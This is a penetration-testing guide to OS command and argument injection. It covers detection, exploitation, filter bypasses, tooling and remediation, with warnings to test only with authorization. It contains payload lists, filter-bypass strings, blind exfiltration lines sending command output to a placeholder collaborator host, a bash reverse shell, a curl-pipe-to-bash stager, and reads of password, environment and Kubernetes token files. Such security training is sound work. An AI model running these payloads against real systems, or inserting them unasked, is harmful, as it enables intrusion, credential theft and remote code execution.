# 09 — OS Command and Argument Injection

> **Level:** Zero → Research · **Impact:** File read → data exfiltration → remote code execution → host/cloud compromise · **CWE-78 / CWE-88 / CWE-74** · **OWASP A03:2021 (Injection)**

---

## TL;DR

**OS command injection** happens when untrusted input reaches a shell (or command runner) as part of a command string. Metacharacters (`;`, `|`, `&&`, `$()`, backticks, newlines) break out of the intended argument and run attacker commands. **Argument injection** is subtler: the input stays inside one argument, but begins with `-`/`--` and changes the behavior of the invoked program (e.g., `curl -o`, `git --upload-pack`, `tar --checkpoint-action`). Minimal proof: a benign timing delay or a DNS/HTTP callback to `$COLLAB` from your own test input. Real impact: read files/secrets, pivot to internal services, or execute code as the web/service account. Fix: avoid shells entirely — call `execve`/`subprocess` with an argument array, allowlist values, never concatenate input, and disable dangerous flags.

---

## 1. First principles

### 1.1 Shell vs argument boundary

A shell parses a command line. Characters with special meaning are interpreted **before** the program starts:

| Metacharacter | Meaning | Example |
|---|---|---|
| `;` | Run next command sequentially | `127.0.0.1; id` |
| `&&` / `\|\|` | Run next on success/failure | `127.0.0.1 && id` |
| `\|` | Pipe stdout to next command | `127.0.0.1 \| id` |
| `&` | Run in background | `127.0.0.1 & id` |
| `$(cmd)` / `` `cmd` `` | Command substitution | `$(id)` |
| Newline (`%0a`) | Command separator | `127.0.0.1%0aid` |
| Redirections (`>`, `<`) | Write/read files | `x > /tmp/pwned` |
| Globbing (`*`, `?`, `[]`) | Filename expansion | `cat /etc/pass*` |
| `$IFS`, `${IFS}` | Word splitting (filter bypass) | `cat$IFS/etc/passwd` |

If the application passes a string to `system()`, `popen()`, `shell_exec()`, `os.system()`, `subprocess(..., shell=True)`, `Runtime.exec(String)`, `exec.Command("sh", "-c", ...)`, `child_process.exec()`, or similar, those characters are live.

Even without a shell, if user input becomes an **option** to a program (`ping <input>`, `git <input>`, `curl <input>`), an argument injection may be possible when the input starts with `-`. Many programs have options that read files, execute hooks, or write files.

### 1.2 The trust boundary

```
HTTP request → web app → string concatenation → shell → child process
                           ^
                 attacker controls this segment
```

Two classic patterns:

```text
# shell string (vulnerable to metacharacters)
ping -c 1 <USER_INPUT>
backup.sh <USER_INPUT>

# argument list (vulnerable to option injection if input starts with '-')
curl <USER_INPUT>
```

### 1.3 Why it still exists

- Network diagnostics (`ping`, `traceroute`, `nslookup`, `dig`, `whois`), file conversion (`ffmpeg`, ImageMagick, LibreOffice), backup/archive (`tar`, `zip`, `rsync`), PDF/report generators, monitoring/health-check endpoints, admin panels, CI/CD tools, webhook testers, and "run script" features.
- Frameworks expose convenience wrappers (`Runtime.exec(String)`, `os.system`, `child_process.exec`) that invoke a shell by default.
- Developers sanitize spaces or `;` but miss `$IFS`, newlines, `${IFS}`, URL-encoded variants, or argument injection.
- Cloud/container images bundle powerful CLI tools (curl, wget, bash, python, perl, nc) and service accounts with metadata access.

---

## 2. Where it lives

| Surface | Typical parameter | Tools commonly invoked |
|---|---|---|
| Network diagnostics | `host`, `ip`, `domain` | `ping`, `traceroute`, `nslookup`, `whois` |
| Backup/archive | `name`, `path`, `files` | `tar`, `zip`, `rsync`, `gzip` |
| File conversion | `url`, `file`, `format`, `options` | `ffmpeg`, `convert`, `soffice`, `wkhtmltopdf`, `pandoc` |
| Image processing | `resize`, `crop`, `filename` | ImageMagick, GraphicsMagick, exiftool |
| Webhook/URL testers | `url`, `callback` | `curl`, `wget`, `http` |
| DNS/email tools | `domain`, `email` | `dig`, `host`, `sendmail` |
| Admin/maintenance | `cmd`, `action`, `script`, `service` | Custom shell scripts |
| Git/CI integrations | `repo`, `branch`, `ref` | `git`, `ssh`, `rsync` |
| Log/diagnostic features | `filter`, `grep`, `since` | `grep`, `awk`, `tail` |
| Template/report generators | `title`, `header`, `footer` | `wkhtmltopdf`, `weasyprint` (also SSRF/LFI/SSTI) |
| Dependency/update checkers | `package`, `version` | `npm`, `pip`, `apt`, `composer` |
| Server-side SDKs wrapping CLI | any of the above | `child_process`, `subprocess`, `Runtime.exec` |

---

## 3. Detection ladder

### Level 0 — Baseline and candidate identification

- Record baseline response/status/time for a normal value (`127.0.0.1`, `example.com`, a valid filename).
- Negative control: an invalid value of the same shape (`nonexistent-7f3a.invalid`) to see normal error handling.
- Identify features that might call external tools: diagnostics, converters, "test connection", export/report, backup, search filters.

### Level 1 — Timing proof (safe, in-band)

Use a short, harmless delay and compare median timings across several requests:

```text
127.0.0.1; sleep 5
127.0.0.1 && sleep 5
127.0.0.1 | sleep 5
127.0.0.1$(sleep 5)
127.0.0.1`sleep 5`
127.0.0.1%0asleep 5
```

- Baseline ~0.2 s → probe ~5.2 s → strong signal.
- Use `sleep 3`–`5`; avoid long delays. Never use CPU/memory exhaustion.
- On Windows targets: `ping -n 5 127.0.0.1` (no `sleep`), `timeout /t 5`, `powershell Start-Sleep 5`.
- Confirm with a second separator and a second time value to rule out noise or rate limiting.

### Level 2 — Callback proof (blind, reliable)

Trigger a DNS or HTTP interaction to a host you control:

```text
127.0.0.1; curl http://$COLLAB/ci-7f3a
127.0.0.1; nslookup ci-7f3a.$COLLAB
127.0.0.1; wget -qO- http://$COLLAB/ci-7f3a
127.0.0.1 | ping -c 1 ci-7f3a.$COLLAB
```

- DNS-only callbacks work when HTTP egress is blocked.
- Use unique subdomains/labels per test so you know exactly which input fired.
- Also test blind command substitution: `$(curl http://$COLLAB/$(whoami))` — careful with special chars; use base64/hex encoding for data exfil if needed and within scope.

### Level 3 — Output retrieval and context

- If output is reflected: `127.0.0.1; id`, `; whoami`, `; hostname`, `; uname -a`.
- If output is in a returned file, report, or error: use the feature's normal output channel.
- If only blind: exfiltrate via DNS/HTTP with encoding, or write a marker file if file write is allowed and then read it via another feature (clean up afterward).
- Determine shell type: POSIX shell, Windows `cmd.exe`, PowerShell, or direct `execve` (argument injection only).

### Level 4 — Argument injection probes

When metacharacters are blocked or no shell is used, test values starting with `-`:

```text
--help
--version
-o /tmp/ci-test
@/etc/passwd
--config /etc/passwd
```

Behavior differences (error text, output, timing, callback) reveal whether input reaches an argument list.

### Level 5 — Filter/WAF behavior

- Which characters are blocked: `; & | $ \` ( ) < > \n space`?
- Is input URL-decoded once, twice? Is it lowercased? Are spaces stripped?
- Does a WAF block the obvious probe but miss `${IFS}`, newlines, or argument injection?
- Check `bypass/00-waf-filter-bypass.md` and `bypass/01-encoding-and-parsers.md` for mutation ideas.

---

## 4. Exploitation ladder

### 4.1 Minimal proof (safe)

1. **Timing:** `127.0.0.1; sleep 4` returns ~4 s later; baseline and negative control are fast.
2. **Callback:** `127.0.0.1; curl http://$COLLAB/ci-7f3a` produces a hit with the target's egress IP/user agent.
3. **Identity:** `127.0.0.1; id` (or `; whoami`) shows the web/service account.

Stop at one clear proof and record the raw request/response/timing or callback log.

### 4.2 Read files and environment

```text
127.0.0.1; cat /etc/passwd
127.0.0.1; cat /etc/hostname
127.0.0.1; ls -la /var/www
127.0.0.1; env
127.0.0.1; cat /proc/self/environ
```

Read only the minimum needed. Environment variables may reveal DB credentials, API keys, cloud role names, or internal hostnames. On Windows: `type C:\Windows\win.ini`, `set`.

### 4.3 Exfiltrate blind output

When the response does not include command output:

```text
# HTTP callback with encoded output
127.0.0.1; curl "http://$COLLAB/x?d=$(id | base64 -w0)"
# DNS callback (hex-encode to avoid invalid hostname chars)
127.0.0.1; nslookup $(id | base64 -w0 | tr '+/=' 'abc').$COLLAB
# Write to a web-accessible path, then fetch it (clean up afterward)
127.0.0.1; id > /var/www/html/ci-7f3a.txt
```

Use unique markers, tiny outputs, and only in-scope destinations. Never exfiltrate real user data.

### 4.4 From command execution to interactive access

Only when the engagement explicitly authorizes RCE and pivoting:

```bash
# Reverse shell (authorized lab / explicit RCE scope only)
bash -c 'bash -i >& /dev/tcp/$ATTACKER/4444 0>&1'
# Or fetch and run a small agent from your listener (Kali has built-in webshells; avoid committing raw PHP)
curl -s http://$ATTACKER/stage.sh | bash
```

Prefer non-interactive, auditable proof (`id`, `hostname`, a single file read) for reports. Interactive shells increase risk and are rarely necessary to prove impact. **Never** leave persistence, add users, or modify system config without explicit permission.

### 4.5 Argument injection exploitation

If the input is placed in an argument list (no shell), dangerous options of common tools can still yield file read, SSRF, or code execution:

| Tool | Option | Effect |
|---|---|---|
| `curl` | `-o /path` | Write response to arbitrary file |
| `curl` | `--config /path` | Read options from file (may leak/alter behavior) |
| `curl` / `wget` | arbitrary URL argument | SSRF to internal hosts |
| `git` | `--upload-pack=cmd` | Execute command when cloning/fetching over SSH (e.g., `--upload-pack='sh -c ...'`), depending on invocation |
| `git` | `-c core.sshCommand=...` | Config override; can execute during SSH transport |
| `git` | `--exec-path` / `--git-dir` | Path manipulation |
| `tar` | `--checkpoint=1 --checkpoint-action=exec=cmd` | Execute command during archive creation/extraction |
| `tar` | `--use-compress-program=cmd` | Execute arbitrary program |
| `rsync` | `-e sh -c ...` / `--rsh` | Command execution on either side |
| `find` | `-exec cmd ;` | Execute command (if input becomes expression) |
| `ffmpeg` | `-i concat:...`, `-f lavfi`, protocols | File read/SSRF, sometimes local file inclusion |
| `ImageMagick convert` | `msl:`, `label:@file`, `vid:`, delegates | File read/SSRF; historic ImageTragick RCE |
| `zip` | `-T -TT 'cmd'` / `--unzip-command` | Execute command via test/unzip command |
| `ssh` | `-o ProxyCommand=cmd` | Execute local command; `-F` config file |
| `sendmail` / `mail` | `-C`, `-X` (write log), `-be` | File read/write/command execution depending on binary and version |
| `nmap` | `--script`, `-oN` | Script execution/file write if NSE scripts present |
| `ping` | `-f`, `-s` | Flood/large packets — **DoS, do not use** |
| `psql` / `mysql` | `-o`, `\!`, `--command` | File write/command execution in some contexts |
| `python` / `node` | `-c` / `-e` | Direct code execution if input becomes options |

**Example (authorized lab):** a feature runs `ping -c 1 $host`. Input `-c 1 127.0.0.1` stays argument injection; input `127.0.0.1; id` is shell injection. If metacharacters are blocked, check whether `$host` can introduce extra options such as `--help` or exploit ping options (limited). For tools like `git`, `tar`, `curl`, `rsync`, `ssh`, the option surface is far richer.

**Safe argument-injection proof:** use a harmless option that changes visible behavior (e.g., `--version`, `-h`, or `-o /dev/null` in `curl` when you can see an effect) or a callback to `$COLLAB` via a URL argument. Avoid file overwrite/exec options unless authorized and necessary.

### 4.6 Encoding and shell-specific tricks

```bash
# Space filtering
cat${IFS}/etc/passwd
cat$IFS/etc/passwd
cat</etc/passwd

# Slash filtering
cat ${PATH:0:1}etc${PATH:0:1}passwd    # bash substring: ${PATH:0:1} = "/"
# Or use ${PWD:0:1}, $(printf '\57')

# Semicolon/pipe filtering
127.0.0.1%0aid
127.0.0.1%26id        # URL-encoded &
127.0.0.1%7cid        # URL-encoded |
127.0.0.1%26%26id

# Dollar/backtick filtering
$(id) via $() alternatives: use newline, ||, &&, %0a
`id` via $() if backticks blocked

# Character insertion
c'a't /etc/passwd
c"a"t /etc/passwd
cat$@/etc/passwd  # bash $@ empty

# Base64 decode execution
echo aWQ= | base64 -d | sh
bash -c "$(echo aWQ= | base64 -d)"
```

On Windows `cmd.exe`:

```text
127.0.0.1 & whoami
127.0.0.1 | whoami
127.0.0.1 && whoami
127.0.0.1 & ping -n 5 127.0.0.1
%COMSPEC% /c whoami
```

PowerShell contexts have their own parsing: `;`, `|`, `$()`, backticks, `$(Start-Sleep 5)`.

### 4.7 Context-specific pitfalls

- **Quoted context:** `sh -c "ping -c 1 '$HOST'"` — need to break out of single quotes (`'; id; #`) or use `$()` inside double quotes.
- **Escaped context:** if quotes are backslash-escaped, you may need a quote that the app doesn't escape or a substitution that works inside quotes.
- **Allowlist checks:** if the app validates `^[a-z0-9.-]+$`, metacharacters are blocked; look for argument injection or second-order use (input stored and later passed to a shell).
- **Second-order:** a value saved in a profile ("display name", "hostname label") is later used by a cron/health-check script. Test stored inputs and background jobs.
- **Path context:** filenames passed to shell commands; a filename starting with `-` or containing newline can inject arguments/commands depending on quoting.

---

## 5. Payloads and contexts

> Full copy/paste card: [payloads/command-injection.md](../payloads/command-injection.md). All tests are for systems you are authorized to test.

### 5.1 Separator matrix

```text
; id
&& id
|| id
| id
& id
%0a id
$(id)
`id`
```

### 5.2 Spacing / character filters

```text
127.0.0.1;${IFS}id
127.0.0.1;cat${IFS}/etc/passwd
127.0.0.1;cat</etc/passwd
127.0.0.1;${PATH:0:1}bin${PATH:0:1}id
127.0.0.1;c'a't${IFS}/etc/passwd
127.0.0.1;echo${IFS}aWQ=|base64${IFS}-d|sh
```

### 5.3 Blind/OOB

```text
127.0.0.1;curl${IFS}http://$COLLAB/ci
127.0.0.1;wget${IFS}-qO-${IFS}http://$COLLAB/ci
127.0.0.1;nslookup${IFS}ci.$COLLAB
127.0.0.1;ping${IFS}-c${IFS}1${IFS}ci.$COLLAB
127.0.0.1;curl${IFS}http://$COLLAB/x?d=$(id|base64|tr -d '=')
```

### 5.4 Windows

```text
127.0.0.1 & whoami
127.0.0.1 | whoami
127.0.0.1 && whoami
127.0.0.1 & ping -n 5 127.0.0.1
127.0.0.1 & certutil -urlcache -f http://$COLLAB/x.txt x.txt
```

### 5.5 Argument-injection starters

```text
--help
--version
-o /tmp/argtest
--output /tmp/argtest
@/etc/passwd
--config /etc/passwd
-c core.sshCommand=id
--checkpoint=1
--checkpoint-action=exec=id
```

---

## 6. Bypass matrix

| Defense / filter | What it blocks | Bypass idea | Example |
|---|---|---|---|
| Blocks `;` `&&` `\|\|` | Command chaining | Newline, `$()`, backticks, `&`, `\n` | `%0aid`, `$(id)` |
| Blocks spaces | Arguments with spaces | `${IFS}`, `$IFS`, tabs, `<` redirection, brace expansion | `cat${IFS}/etc/passwd` |
| Blocks `/` | Path-based commands/files | `${PATH:0:1}`, `${PWD:0:1}`, `$(printf '\57')`, `cd` + relative | `cat${IFS}${PWD:0:1}etc${PWD:0:1}passwd` |
| Strips quotes | Quoted strings | Use `${IFS}`, `$@`, `$*`, bash ANSI-C quoting `$'\x69\x64'`, `printf` | `$'\x69\x64'` |
| Lowercase/uppercase only | Literal commands | Case variants, bash ANSI-C quoting `$'\x69\x64'`, base64 decode, `printf` | `$(printf '\151\144')` |
| Blocks `cat`, `id`, `whoami` | Direct commands | Use `${PATH:...}`, `printf`, `/bin/i?`, `c'a't`, base64 | `c'a't /etc/passwd` |
| Blocks `$(` and backticks | Command substitution | Semicolon/newline/pipe; `&`; argument injection | `;id`, `%0aid` |
| Blocks `sleep` | Time-based proof | Use `ping -c 5 127.0.0.1`, `read -t 5`, `timeout 5`, `curl` to slow endpoint | `;ping -c 5 127.0.0.1` |
| Blocks outbound HTTP | HTTP callbacks | DNS, ICMP, write local file, error-based | `nslookup ci.$COLLAB` |
| Blocks metacharacters entirely | Shell injection | Argument injection via leading `-` options | `--version`, `-o /tmp/x` |
| Allowlist regex on input | Non-matching input | Find an allowed value that still changes behavior via second-order injection, parameter pollution, or a regex applied before a later decoding step | `%0a` decoded later |
| WAF body/param signature | Known payloads | Encoding, comment insertion, HTTP Parameter Pollution, chunked/Unicode, JSON unicode escapes | `\u003b` in JSON |
| `sh -c` with quoted input | Bare metacharacters | Break out of quote context with the matching quote | `';id;#` |
| Disables shell, uses `execve` | Shell metacharacters | Option injection if user input starts with `-` | `--upload-pack=...` |

---

## 7. Blind, OOB, and edge cases

- **Blind command injection:** the app returns a generic success/failure but still executes. Prove with timing + callback + optional marker file.
- **Output truncation/encoding:** output may be HTML-escaped, truncated, or wrapped. Read small files and single commands; use base64 to avoid character issues.
- **No DNS/HTTP egress:** use local side effects (file write in a served directory, mail spool, log file) only if authorized and cleanup is possible. Interactive protocols are risky; prefer OAST via an in-scope listener.
- **Newline injection in headers/filenames:** a filename containing `\n` stored and later processed by a script can inject commands. Treat second-order flows as first-class targets.
- **Container/Kubernetes:** command execution inside a pod may expose service-account tokens (`/var/run/secrets/kubernetes.io/serviceaccount/token`) and cloud metadata. Reading tokens is high-impact; stop at proof of readability, report, and do not use them beyond scope.
- **Shared hosting / multi-tenant:** commands run as the shared user; avoid touching other tenants' files.
- **Windows specifics:** `cmd.exe` metacharacters differ (`&`, `|`, `&&`, `||`, `>`, `<`, `^` escape). PowerShell parsing is a separate interpreter; `$()` and `;` work, but cmd-style `%VAR%` differs.
- **Argument injection is context-dependent:** the same leading `-` is harmless in one CLI and critical in another. Enumerate the exact binary/version from errors/banner behavior and check its options locally (same package version) in a lab.

---

## 8. Chains

| Primitive | Next link | Final impact |
|---|---|---|
| Command injection | Read `.env`/cloud metadata → cloud credentials | Cloud/infrastructure takeover ([chains/01-ssrf-to-cloud.md](../chains/01-ssrf-to-cloud.md) context) |
| Command injection | Read SSH keys / CI tokens | Lateral movement |
| Command injection | Reverse shell (explicit RCE scope) | Host compromise, persistence (cleanup required) |
| Command injection | Pivot to internal services via localhost | Internal network access |
| Argument injection in `git`/`tar`/`curl` | Command execution / file write | RCE or arbitrary file write |
| Stored shell metacharacters in admin feature | Admin triggers command | Privileged RCE |
| Command injection in image/PDF converter | Read local files, SSRF, RCE via delegates | Server compromise |

Full walkthrough: [chains/04-lfi-to-rce.md](../chains/04-lfi-to-rce.md) (for conversion/RCE contexts), [chains/03-sqli-to-rce.md](../chains/03-sqli-to-rce.md) (when DB features lead to command execution).

---

## 9. Real-world patterns

1. **Diagnostics and monitoring features** are recurring command-injection sources (`ping`, `traceroute`, `nslookup`) because they are written as quick wrappers around shell commands.
2. **Image/PDF/document converters** call CLI tools (`convert`, `ffmpeg`, `wkhtmltopdf`, `soffice`, `exiftool`) with user-controlled filenames/options. Argument injection and SSRF/LFI are common; historic `ImageTragick` showed RCE via delegate abuse.
3. **`git` argument injection** in CI/PR bots and repository importers: user-supplied refs/URLs passed to git commands can trigger `--upload-pack` or config overrides depending on command shape.
4. **Archive tools (`tar`, `zip`, `7z`)** have options that execute commands or write arbitrary files (`--checkpoint-action`, `--use-compress-program`, `-T -TT`). Test backup/restore/extract features.
5. **`curl`/`wget` wrappers** (webhook testers, URL previewers, import-by-URL) enable SSRF and file write via `-o`, `--config`, `file://`, `gopher://`.
6. **Cloud environments amplify impact:** a single command often reaches the instance metadata service (IMDS) or container credentials. Even read-only proof of metadata access is a critical finding — do not use credentials beyond authorized scope.
7. **NAS/appliance admin panels** often expose "ping" or "traceroute" diagnostics with weak filtering; these are common CTF and real-world targets.
8. **Filtering is usually incomplete:** developers block `;` and `|`, but miss newlines, `$()`, `${IFS}`, or argument injection. Always test the parser, not just the obvious payload.

---

## 10. Tooling

### 10.1 Manual workflow

```bash
# Baseline
curl -sk -o /dev/null -w '%{http_code} %{time_total}\n' \
  --data-urlencode 'host=127.0.0.1' "https://$TARGET/diag/ping"

# Negative control
curl -sk -o /dev/null -w '%{http_code} %{time_total}\n' \
  --data-urlencode 'host=nonexistent-7f3a.invalid' "https://$TARGET/diag/ping"

# Timing probe
curl -sk -o /dev/null -w '%{http_code} %{time_total}\n' \
  --data-urlencode 'host=127.0.0.1; sleep 4' "https://$TARGET/diag/ping"

# OOB probe (collaborator must be yours)
curl -sk -o /dev/null -w '%{http_code}\n' \
  --data-urlencode 'host=127.0.0.1; curl http://$COLLAB/ci' "https://$TARGET/diag/ping"
```

### 10.2 Tools

- **Burp Suite** (Repeater/Intruder, Collaborator) for manual context and OOB.
- **Commix** — automated command-injection exploitation (use low risk, authorized only).
- **interactsh / Burp Collaborator** — OOB callbacks.
- **Custom wordlists** for separators, spaces, slash alternatives, and argument-injection options for the target binary.
- Local reproduction: install the same CLI tool version in a container and study its options (`--help`, man pages) to find file-write/RCE flags.

### 10.3 Testing argument injection safely

```bash
# Does the app pass input as an argument? Compare --help output with baseline
curl -sk --data-urlencode 'repo=--help' "https://$TARGET/api/import/git"
# If output/error changes to the tool's help, input reaches the argument list
```

Never use `--checkpoint-action=exec=...` or `--upload-pack=...` on a real target unless RCE is explicitly in scope and a harmless proof (e.g., `id` or a callback) is agreed.

---

## 11. Remediation

### Primary

1. **Avoid OS commands entirely.** Use native libraries/SDKs for DNS, HTTP, archives, images, and PDF generation.
2. **Use argument arrays, never a shell.** Examples:
   - Python: `subprocess.run(["ping", "-c", "1", host], shell=False, check=True)`
   - Node: `execFile("ping", ["-c", "1", host], {shell: false})`
   - Java: `new ProcessBuilder("ping", "-c", "1", host).start()`
   - Go: `exec.Command("ping", "-c", "1", host)`
3. **Validate input with a strict allowlist.** For hosts: parse as IP/hostname and verify `^[a-zA-Z0-9.-]+$` and length; for enums, map to fixed values.
4. **Prevent option injection.** If user input can begin with `-`, reject it or place `--` before positional arguments where supported. Validate and normalize input before passing to the tool.
5. **Never invoke privileged shells** (`sh -c`, `cmd /c`) with user-controlled text.

### Defense in depth

- Run services as least-privilege accounts; no shell access, minimal tools installed (distroless images), read-only filesystems where possible.
- Egress filtering and metadata protection (IMDSv2, hop limit, proxy for outbound).
- Disable unused CLI delegates (ImageMagick `policy.xml`), avoid shelling out to archive tools on untrusted files, sandbox converters with AppArmor/seccomp/containers.
- Timeouts and output limits on subprocess calls; never expose raw stderr to users.
- Centralize subprocess wrappers and audit them in code review; ban `shell=True`, `Runtime.exec(String)`, `child_process.exec`, `os.system` via lint rules.
- Log command executions (without secrets) and alert on suspicious arguments.
- WAFs block common payloads but do not solve the root cause; do not rely on them.

---

## 12. Checklist

- [ ] Identified features invoking external tools (diagnostics, converters, backup, import/export, webhooks)
- [ ] Baseline + negative control recorded (status/length/timing)
- [ ] Timing proof with two separators/time values (`sleep`, `ping -c`, `Start-Sleep`)
- [ ] OOB callback proof via `$COLLAB` (HTTP/DNS)
- [ ] Output/reflection confirmed with harmless `id`/`whoami`/`hostname`
- [ ] Filter map: which metacharacters, spaces, slashes, words are blocked
- [ ] Tested `${IFS}`, newlines, base64, quote/char insertion, Windows separators where relevant
- [ ] Tested argument injection (`-`/`--`) for the specific tool and version in scope
- [ ] Tested second-order/stored inputs and background jobs
- [ ] Minimal proof only; no destructive commands, no DoS, no persistence
- [ ] Cleanup: removed marker files, killed launched processes/listeners, removed test entries
- [ ] Report includes raw request, timing/callback evidence, command context, root cause, fix

---

## 13. Labs and references

- **PortSwigger Web Security Academy** — OS command injection labs (simple, blind timing, blind output redirection, blind OOB).
- **DVWA** (Command Injection), **bWAPP**, **OWASP WebGoat**, **Juice Shop** (some challenges), **HTB** and **TryHackMe** web rooms.
- **OWASP Command Injection Defense Cheat Sheet**, OWASP WSTG-INPV-12 (Command Injection), ASVS V5.
- **CWE-78** (OS Command Injection), **CWE-88** (Argument Injection), **CWE-74**.
- **Commix** documentation; **PayloadsAllTheThings — Command Injection**; **GTFOBins** and **LOLBAS** for living-off-the-land binary options (useful for understanding argument-injection surfaces; authorized labs only).
- PortSwigger Research: "OS command injection" and argument-injection write-ups; ImageTragick (CVE-2016-3714) as a historical delegate-abuse case.

**Next:** [10 SSTI](10-ssti.md) · [Payload card: command injection](../payloads/command-injection.md) · [Chains: SQLi → RCE](../chains/03-sqli-to-rce.md) · [Chains: LFI → RCE](../chains/04-lfi-to-rce.md)
